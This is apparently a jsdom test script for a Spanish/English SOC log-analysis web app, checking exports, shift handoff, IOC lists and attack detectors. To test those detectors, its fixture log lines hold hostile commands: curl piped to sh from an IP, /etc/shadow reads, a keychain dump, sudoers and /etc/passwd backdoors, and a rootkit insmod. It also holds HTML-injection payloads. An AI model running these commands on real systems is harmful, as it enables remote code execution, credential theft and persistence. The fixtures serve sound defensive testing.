// Operación de SOC en la interfaz: exportaciones, calidad de datos, falsos positivos, relevo, cambios, fichas y listas IOC.
const { JSDOM, VirtualConsole } = require('jsdom');
const fs = require('fs');
const html = fs.readFileSync(process.argv[2], 'utf8');
const results = [];
const check = (n, ok, x = '') => results.push((ok ? 'PASS ' : 'FAIL ') + n + (x ? ' — ' + x : ''));
const wait = (ms) => new Promise((r) => setTimeout(r, ms));
(async () => {
  const vc = new VirtualConsole();
  const stubChart = function () { this.destroy = () => {}; this.toBase64Image = () => 'data:image/png;base64,AA=='; this.update = () => {}; };
  stubChart.getChart = () => null; stubChart.defaults = { plugins: {}, scales: {}, color: '', borderColor: '' };
  const dom = new JSDOM(html.replace(/<script src="(https:\/\/cdnjs|https:\/\/cdn\.jsdelivr|vendor\/)[^"]+"><\/script>/g, ''), {
    url: 'http://localhost/', runScripts: 'dangerously', pretendToBeVisual: true, virtualConsole: vc,
    beforeParse(win) {
      win.XLSX = { read: () => ({}), utils: { sheet_to_json: () => [] }, SSF: {} };
      win.Chart = stubChart; win.jspdf = { jsPDF: function () { return new Proxy({}, { get: () => () => {} }); } };
      win.alert = () => {}; win.confirm = () => true;
      win.TextDecoder = require('util').TextDecoder; // jsdom no lo incluye; el navegador sí
      win.URL.createObjectURL = () => 'blob:x'; win.URL.revokeObjectURL = () => {};
    },
  });
  const w = dom.window, d = w.document;
  let errores = [];
  w.addEventListener('error', (e) => errores.push(e.message));
  await wait(300);
  await w.loadDemo(); await wait(500);
  const txt = (id) => (d.getElementById(id) || { textContent: '' }).textContent;

  check('la lógica pura está cargada', typeof w.SOCOP === 'object' && typeof w.SOCOP.iocAStix === 'function');
  check('botones de exportación nuevos presentes', ['incTickets', 'iocStix', 'covNav', 'covSigma'].every((id) => d.getElementById(id)));
  check('calidad de datos se dibuja tras analizar', /Eventos:/.test(txt('calidadDatos')) || /Events:/.test(txt('calidadDatos')), txt('calidadDatos').slice(0, 60));
  check('la calidad lista los campos del archivo', /Campos del archivo|File fields/.test(txt('calidadDatos')));
  check('falsos positivos y métricas se muestran', /Falsos positivos y métricas|False positives and metrics/.test(txt('opMetricas')));

  // Exportaciones: no deben lanzar errores y deben producir contenido
  let capturas = [];
  const origDl = w.HTMLAnchorElement.prototype.click;
  w.HTMLAnchorElement.prototype.click = function () { capturas.push(this.download); };
  d.getElementById('iocStix').click(); await wait(50);
  check('STIX: descarga un archivo .stix.json', capturas.some((n) => /\.stix\.json$/.test(n)), capturas.join(','));
  d.getElementById('incTickets').click(); await wait(50);
  check('tickets: descarga un CSV', capturas.some((n) => /^tickets_.*\.csv$/.test(n)));
  d.getElementById('covNav').click(); await wait(50);
  check('Navigator: descarga la capa JSON', capturas.some((n) => /^attack_navigator_.*\.json$/.test(n)));
  d.getElementById('covSigma').click(); await wait(50);
  check('Sigma: descarga el YAML con todas las reglas del catálogo', capturas.some((n) => /^sigma_soclens_.*\.yml$/.test(n)) && w.SOCOP.sigmaDocumento(w.eval('COBERTURA_REGLAS').map((r) => ({ ...r, technique_ids: r.t, title: r.es }))).total === w.eval('COBERTURA_REGLAS').length);
  w.HTMLAnchorElement.prototype.click = origDl;

  // Relevo desde la ficha de incidente
  const inc = w.eval('INCIDENTS')[0];
  w.openIncident(inc.id); await wait(150);
  check('la ficha muestra la sección de equipos y relevo', /Equipos y contexto|Hosts and context/.test(d.getElementById('modal').textContent) && /Relevo de turno|Shift handoff/.test(d.getElementById('modal').textContent));
  d.getElementById('rProx').value = 'Confirmar con el dueño del equipo';
  d.getElementById('rTurno').value = 'Mañana';
  d.getElementById('rPor').value = 'Ana Pérez';
  d.querySelector(`[data-rel-add="${inc.key}"]`).click(); await wait(150);
  const rel = w.eval('RELEVO')[inc.key] || [];
  check('registrar relevo guarda la entrada con su turno y responsable', rel.length === 1 && rel[0].proximo === 'Confirmar con el dueño del equipo' && rel[0].turno === 'Mañana' && rel[0].por === 'Ana Pérez');
  check('el nombre del analista se recuerda en este navegador', w.eval("lsGet('analista', '')") === 'Ana Pérez');
  check('el relevo aparece en la pestaña de incidentes', /Confirmar con el dueño/.test(txt('relevoGlobal')));
  check('el relevo se guarda por archivo (clave relevo:)', Object.keys(w.localStorage).some((k) => /relevo:/.test(k)));
  check('sin próximo paso no se registra', (() => { d.getElementById('rProx').value = ''; d.querySelector(`[data-rel-add="${inc.key}"]`).click(); return (w.eval('RELEVO')[inc.key] || []).length === 1; })());

  // Cambios conocidos y fichas
  const t0 = new Date(inc.t0).getTime();
  const pad = (n) => String(n).padStart(2, '0');
  const local = (ms) => { const x = new Date(ms); return `${x.getFullYear()}-${pad(x.getMonth() + 1)}-${pad(x.getDate())}T${pad(x.getHours())}:${pad(x.getMinutes())}`; };
  d.getElementById('cIni').value = local(t0 - 30 * 60000);
  d.getElementById('cFin').value = local(t0 - 20 * 60000);
  d.getElementById('cDesc').value = 'Parche previo a la ventana';
  d.getElementById('addCambio').click(); await wait(50);
  check('cambio conocido se guarda y se lista', (w.eval('CAMBIOS') || []).length === 1 && /Parche previo/.test(txt('listaCambios')));
  d.getElementById('cDesc').value = '';
  d.getElementById('cIni').value = local(t0);
  d.getElementById('addCambio').click(); await wait(50);
  check('cambio sin descripción no se guarda', (w.eval('CAMBIOS') || []).length === 1);
  d.getElementById('fichasEq').value = `${inc.hosts[0] || 'SRV-01'};TI;Windows Server 2022;sí`;
  d.getElementById('applyFichas').click(); await wait(50);
  check('fichas guardan el número de equipos', /1 equipo|1 host/.test(txt('fichasNote')), txt('fichasNote'));
  d.getElementById('listasIOC').value = '203.0.113.9\nIP,198.51.100.7\nbad line here, ???';
  d.getElementById('applyListas').click(); await wait(80);
  check('listas IOC cuentan los valores válidos', /2 valor|2 value/.test(txt('listasNote')), txt('listasNote'));
  check('listas IOC reportan la línea no reconocida (la 3)', /no reconocidas: 3|Unrecognized lines: 3/.test(txt('listasNote')), txt('listasNote'));

  // Inyección: datos con marcado no deben crear elementos al pintar la ficha ni la línea de tiempo
  w.eval(`(() => { const i = INCIDENTS[0]; i.users = [...(i.users || []), '<img id="pwnU" src=x onerror="1">']; i.hosts = [...(i.hosts || []), '<img id="pwnH" src=x>']; i.ips = [...(i.ips || []), '<b id="pwnI">x</b>']; })()`);
  w.openIncident(inc.id); await wait(150);
  check('marcado en cuentas/equipos no crea elementos en la ficha', !d.getElementById('pwnU') && !d.getElementById('pwnH') && !d.getElementById('pwnI') && d.querySelectorAll('#modal img').length === 0);
  check('el texto con marcado se muestra como texto', d.getElementById('modal').textContent.includes('<img id="pwnH"'));
  // Tácticas: todas las de ATT&CK v20.1 (datos) tienen posición y etiqueta en ambos idiomas; los detectores solo usan tácticas de la lista
  {
    const tecnicas = require(require('path').join(__dirname, '..', 'data', 'attack', 'techniques.json')).techniques;
    const kebabATitulo = (k) => k.split('-').map((p) => (p === 'and' ? p : p[0].toUpperCase() + p.slice(1))).join(' ').replace(/^(\w)/, (m) => m.toUpperCase()).replace(' and ', ' and ');
    const deDatos = [...new Set(tecnicas.flatMap((t) => t.tactics || []).map(kebabATitulo))];
    const lista = w.eval('TACTICAS'), en = w.eval('TAC_EN'), es = w.eval('TAC_PLAIN');
    const faltan = deDatos.filter((t) => !lista.includes(t));
    check('todas las tácticas de ATT&CK v20.1 están en la lista de la app', faltan.length === 0, faltan.join(', '));
    const sinEtiqueta = lista.filter((t) => !en[t] || !es[t]);
    check('cada táctica tiene etiqueta en español e inglés', sinEtiqueta.length === 0, sinEtiqueta.join(', '));
    check('la lista tiene 15 tácticas más "Otras anomalías"', lista.length === 16 && lista[lista.length - 1] === 'Other');
    const usadas = w.eval('PATRONES').map((p) => p.tactic).concat(['Other', 'Exfiltration', 'Stealth']);
    check('los detectores usan solo tácticas de la lista', usadas.every((t) => lista.includes(t)), usadas.filter((t) => !lista.includes(t)).join(', '));
    check('Defense Evasion ya no aparece en la app', !lista.includes('Defense Evasion') && !es['Defense Evasion']);
  }
  // Importación de archivos de listas IOC (CSV y STIX) a través del selector de archivo
  const cargarArchivo = async (nombre, contenido) => {
    const input = d.getElementById('listasFile');
    const archivo = new w.File([contenido], nombre, { type: 'text/plain' });
    Object.defineProperty(input, 'files', { value: [archivo], configurable: true });
    input.dispatchEvent(new w.Event('change'));
    await wait(120);
  };
  d.getElementById('listasIOC').value = '';
  await cargarArchivo('lista.csv', 'tipo,valor\nip,203.0.113.50\nurl,https://evil.example/x\n');
  check('CSV con encabezado tipo/valor se importa al área de listas', /203\.0\.113\.50/.test(d.getElementById('listasIOC').value) && /evil\.example/.test(d.getElementById('listasIOC').value));
  check('la importación informa cuántos valores leyó', /2 valor\(es\) leídos|2 value\(s\) read/.test(txt('listasNote')), txt('listasNote'));
  const stix = JSON.stringify({ type: 'bundle', objects: [{ type: 'indicator', pattern: "[ipv4-addr:value = '198.51.100.77']" }] });
  d.getElementById('listasIOC').value = '';
  await cargarArchivo('lista.stix.json', stix);
  check('STIX 2.1 importa el valor del patrón', /198\.51\.100\.77/.test(d.getElementById('listasIOC').value));
  const grande = 'x'.repeat(5 * 1024 * 1024 + 10);
  d.getElementById('listasIOC').value = 'previo';
  await cargarArchivo('grande.txt', grande);
  check('archivo de más de 5 MB no se importa y avisa', d.getElementById('listasIOC').value === 'previo');
  // Borrado global: cancelar no borra nada
  const relevoAntes = JSON.stringify(w.eval('RELEVO'));
  w.confirm = () => false;
  d.getElementById('limpiarGlobales').click(); await wait(60);
  check('cancelar el borrado global no elimina nada', (w.eval('CAMBIOS') || []).length === 1 && Object.keys(w.eval('FICHAS') || {}).length > 0);
  // Borrado global con confirmación: borra cambios, fichas y listas, y no toca el relevo ni los casos
  w.confirm = () => true;
  const incsAntes = w.eval('INCIDENTS').length;
  d.getElementById('limpiarGlobales').click(); await wait(80);
  check('borrado global limpia cambios, fichas y listas', (w.eval('CAMBIOS') || []).length === 0 && Object.keys(w.eval('FICHAS') || {}).length === 0 && w.eval('LISTAS').total === 0);
  check('borrado global no toca el relevo ni los incidentes', JSON.stringify(w.eval('RELEVO')) === relevoAntes && w.eval('INCIDENTS').length === incsAntes);
  check('borrado global limpia el almacenamiento de cambios, fichas y listas', !Object.keys(w.localStorage).some((k) => /:(cambios|fichas|listasIOC)$/.test(k)));
  // Codificación de archivos de texto: UTF-8 (con o sin BOM) y Windows-1252 de respaldo
  {
    const utf8 = w.eval("new Uint8Array([0x73,0x65,0x73,0x69,0xc3,0xb3,0x6e,0x0a]).buffer");
    const cp1252 = w.eval("new Uint8Array([0x73,0x65,0x73,0x69,0xf3,0x6e,0x0a]).buffer");
    const conBom = w.eval("new Uint8Array([0xef,0xbb,0xbf,0x73,0x65,0x73,0x69,0xc3,0xb3,0x6e]).buffer");
    check('UTF-8 se decodifica con acentos', w.decodificarTexto(utf8).trim() === 'sesión');
    check('Windows-1252 se usa si el texto no es UTF-8 válido', w.decodificarTexto(cp1252).trim() === 'sesión');
    check('UTF-8 con BOM no deja el BOM en el texto', w.decodificarTexto(conBom) === 'sesión');
  }
  // Detectores nuevos: barrido de red (exterior e interior) y archivado de datos (Collection)
  {
    const base = Date.parse('2026-12-07T10:00:00');
    const fila = (min, ip, dest, action, proc = '') => ({ Timestamp: new Date(base + min * 60000).toISOString(), User: '', SourceIP: ip, Destination: dest, Host: '', EventID: '', Action: action, Status: 'Failure', Process: proc, LogonType: '', Department: '' });
    const filas = [];
    for (let k = 0; k < 8; k++) filas.push(fila(k * 0.5, '203.0.113.99', '10.10.1.' + (20 + k), 'Denied by firewall'));
    for (let k = 0; k < 6; k++) filas.push(fila(k, '10.10.1.200', '10.10.2.' + (30 + k), 'Blocked'));
    for (let k = 0; k < 3; k++) filas.push(fila(30 + k, '198.51.100.5', '10.10.1.' + (40 + k), 'Denied'));
    filas.push(fila(40, '10.10.1.50', '', 'Success', '7z.exe a -pSecreto C:\\datos\\nomina.7z C:\\datos\\nomina'));
    await w.loadRows(filas, { name: 'prueba-deteccion.csv', hash: 'deteccion-1', size: 1, sheets: [{ name: 'T', rows: filas.length, headerRow: 1, cols: 10 }], date1904: false });
    await wait(400);
    const F = w.eval('FINDINGS');
    const ext = F.find((f) => f.cat === 'Barrido de red' && /exterior/.test(f.title));
    const int = F.find((f) => f.cat === 'Barrido de red' && /interna/.test(f.title));
    check('barrido desde el exterior genera un hallazgo de Reconocimiento (T1595)', !!ext && ext.tactic === 'Reconnaissance' && ext.mitre.includes('T1595'), ext ? ext.title : 'sin hallazgo');
    check('barrido desde la red interna genera un hallazgo de Descubrimiento (T1046)', !!int && int.tactic === 'Discovery' && int.mitre.includes('T1046'));
    check('menos de 5 destinos no genera barrido', !F.some((f) => f.title && /198\.51\.100\.5/.test(f.title)));
    const arch = F.find((f) => f.tactic === 'Collection');
    check('archivado con contraseña se detecta como Collection (T1560.001)', !!arch && arch.mitre.includes('T1560.001'), arch ? arch.title : 'sin hallazgo');
    check('los hallazgos nuevos tienen título en inglés', /Network sweep from outside/.test(w.eval("findingEn(FINDINGS.find((f) => f.cat === 'Barrido de red' && /exterior/.test(f.title))).title")) && /Data archived/.test(w.eval("findingEn(FINDINGS.find((f) => f.tactic === 'Collection')).title")));
    check('las tácticas nuevas aparecen en el informe por etapas', w.eval("REP_STAGES.flatMap((s) => s.tactics)").includes('Reconnaissance') && w.eval("REP_STAGES.flatMap((s) => s.tactics)").includes('Collection'));
  }
  // Logs de texto de Linux y macOS: se cargan como archivo y generan hallazgos
  {
    const lineas = [
      'Dec  7 10:00:01 web01 sshd[1234]: Failed password for invalid user admin from 203.0.113.9 port 51234 ssh2',
      'Dec  7 10:00:09 web01 sshd[1236]: Accepted publickey for jperez from 198.51.100.7 port 40000 ssh2: RSA SHA256:abc',
      'Dec  7 10:01:00 web01 sudo:    jperez : TTY=pts/0 ; PWD=/home/jperez ; USER=root ; COMMAND=/usr/bin/cat /etc/shadow',
      'Dec  7 10:02:00 web01 useradd[3000]: new user: name=backdoor, UID=1002, GID=1002, home=/home/backdoor, shell=/bin/bash',
      'Dec  7 10:03:00 web01 CRON[4000]: (root) CMD (curl -s http://203.0.113.5/x.sh | sh)',
      '2026-12-07 10:04:00.000000-0400 mac-01 sudo[88]: jperez : TTY=ttys000 ; PWD=/Users/jperez ; USER=root ; COMMAND=/usr/bin/security dump-keychain -d login.keychain',
      '2026-12-07 10:05:00.000000-0400 mac-01 launchd[1]: Load /Library/LaunchAgents/com.evil.plist',
    ];
    const bytes = Buffer.from(lineas.join('\n'), 'utf8');
    const archivo = { name: 'auth-y-mac.log', size: bytes.length, lastModified: Date.parse('2026-12-07T12:00:00'), arrayBuffer: async () => bytes.buffer.slice(bytes.byteOffset, bytes.byteOffset + bytes.byteLength) };
    await w.handleFile(archivo);
    await wait(500);
    const F = w.eval('FINDINGS');
    const titulos = F.map((f) => f.title);
    check('un .log de syslog y macOS se carga como filas', w.eval('RAW.length') === lineas.length, 'filas ' + w.eval('RAW.length'));
    check('curl/wget que se ejecuta en una shell se detecta', F.some((f) => f.title === 'Descarga que se ejecuta directamente en una shell'), titulos.join(' | ').slice(0, 200));
    check('creación de cuenta local en Linux se detecta', F.some((f) => f.title === 'Cuenta local creada o añadida a un grupo privilegiado'));
    check('volcado del llavero de macOS se detecta', F.some((f) => f.title === 'Acceso al llavero de macOS'));
    check('persistencia con launchd en macOS se detecta', F.some((f) => f.title === 'Persistencia con launchd en macOS'));
    check('inicio de sesión SSH correcto aparece en el análisis', w.eval('RAW.some((r) => /Inicio de sesión correcto/.test(r.Action))'));
  }
  // Patrones de Linux y macOS nuevos: clave SSH, sudoers, módulo del kernel, cuarentena y TCC
  {
    const lineas = [
      'Dec  7 11:00:01 web01 bash[5000]: echo ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIExample >> /root/.ssh/authorized_keys',
      'Dec  7 11:00:10 web01 bash[5001]: echo "jperez ALL=(ALL) NOPASSWD:ALL" >> /etc/sudoers',
      'Dec  7 11:00:20 web01 bash[5002]: insmod /tmp/rootkit.ko',
      'Dec  7 11:00:25 web01 bash[5003]: echo "backdoor:x:0:0::/root:/bin/bash" >> /etc/passwd',
      '2026-12-07 11:00:30.000000-0400 mac-01 sudo[90]: jperez : TTY=ttys001 ; PWD=/Users/jperez/Downloads ; USER=root ; COMMAND=/usr/bin/xattr -d com.apple.quarantine /Users/jperez/Downloads/app.dmg',
      '2026-12-07 11:00:40.000000-0400 mac-01 sqlite3[91]: writing /Library/Application Support/com.apple.TCC/TCC.db',
    ];
    const bytes = Buffer.from(lineas.join('\n'), 'utf8');
    await w.handleFile({ name: 'nuevos-patrones.log', size: bytes.length, lastModified: Date.parse('2026-12-07T12:00:00'), arrayBuffer: async () => bytes.buffer.slice(bytes.byteOffset, bytes.byteOffset + bytes.byteLength) });
    await wait(500);
    const F = w.eval('FINDINGS');
    check('clave SSH añadida a authorized_keys se detecta', F.some((f) => f.title === 'Clave SSH añadida o modificada'));
    check('cambio en sudoers se detecta', F.some((f) => f.title === 'Cambio en la configuración de sudo'));
    check('carga de módulo de kernel se detecta', F.some((f) => f.title === 'Carga de módulo de kernel'));
    check('quitar la cuarentena de macOS se detecta', F.some((f) => f.title === 'Eliminación de la marca de cuarentena de macOS'));
    const sinIngles = w.eval('PATRONES').map((x) => x.title).filter((t) => !w.eval('RULE_TITLE_EN')[t]);
    check('cada patrón de comandos tiene su título en inglés', sinIngles.length === 0, sinIngles.join(' | '));
    check('los títulos nuevos tienen inglés', w.eval("findingEn(FINDINGS.find((f) => f.title === 'Carga de módulo de kernel')).title") === 'Kernel module loaded' && w.eval("findingEn(FINDINGS.find((f) => f.title === 'Clave SSH añadida o modificada')).title") === 'SSH key added or changed');
    check('escritura directa en /etc/passwd se detecta', F.some((f) => f.title === 'Escritura directa en /etc/passwd, /etc/shadow o /etc/group'));
    check('cambio en TCC de macOS se detecta', F.some((f) => f.title === 'Modificación de los permisos de privacidad de macOS (TCC)'));
  }
  // Puerto de destino: mapeo de columnas y escaneo de puertos frente a barrido de red
  {
    const base = Date.parse('2026-12-07T10:00:00');
    const fila = (min, ip, dest, port, action) => ({ Timestamp: new Date(base + min * 60000).toISOString(), User: '', SourceIP: ip, Destination: dest, DestinationPort: String(port), Host: '', EventID: '', Action: action, Status: 'Failure', Process: '', LogonType: '', Department: '' });
    const filas = [];
    [22, 23, 80, 443, 3389, 8080].forEach((pt, k) => filas.push(fila(k * 0.3, '203.0.113.77', '10.10.1.5', pt, 'Denied by firewall')));
    for (let k = 0; k < 6; k++) filas.push(fila(k * 0.3, '198.51.100.8', '10.10.1.' + (20 + k), 445, 'Denied by firewall'));
    await w.loadRows(filas, { name: 'puertos.csv', hash: 'puertos-1', size: 1, sheets: [{ name: 'T', rows: filas.length, headerRow: 1, cols: 10 }], date1904: false });
    await wait(400);
    check('la columna DestinationPort se asigna al puerto de destino', w.eval('map.port') === 'DestinationPort' && w.eval('map.dest') === 'Destination', 'port=' + w.eval('map.port') + ' dest=' + w.eval('map.dest'));
    const F = w.eval('FINDINGS');
    check('muchos puertos contra un mismo equipo es un escaneo de puertos', F.some((f) => f.title === 'Escaneo de puertos desde el exterior: 203.0.113.77'), F.map((f) => f.title).join(' | ').slice(0, 200));
    check('el mismo puerto contra varios equipos sigue siendo un barrido', F.some((f) => f.title === 'Barrido de red desde el exterior: 198.51.100.8'));
    check('el escaneo de puertos tiene título en inglés', w.eval("findingEn(FINDINGS.find((f) => /Escaneo de puertos/.test(f.title))).title") === 'Port scan from outside: 203.0.113.77');
  }
  check('sin errores de página', errores.length === 0, errores.slice(0, 3).join(' | '));
  const bad = results.filter((r) => r.startsWith('FAIL')).length;
  results.forEach((r) => console.log(r));
  console.log(bad ? `FALLOS: ${bad}` : 'Todas las comprobaciones pasaron.');
  dom.window.close();
  process.exit(bad ? 1 : 0);
})().catch((e) => { console.error('ERROR', e); process.exit(1); });
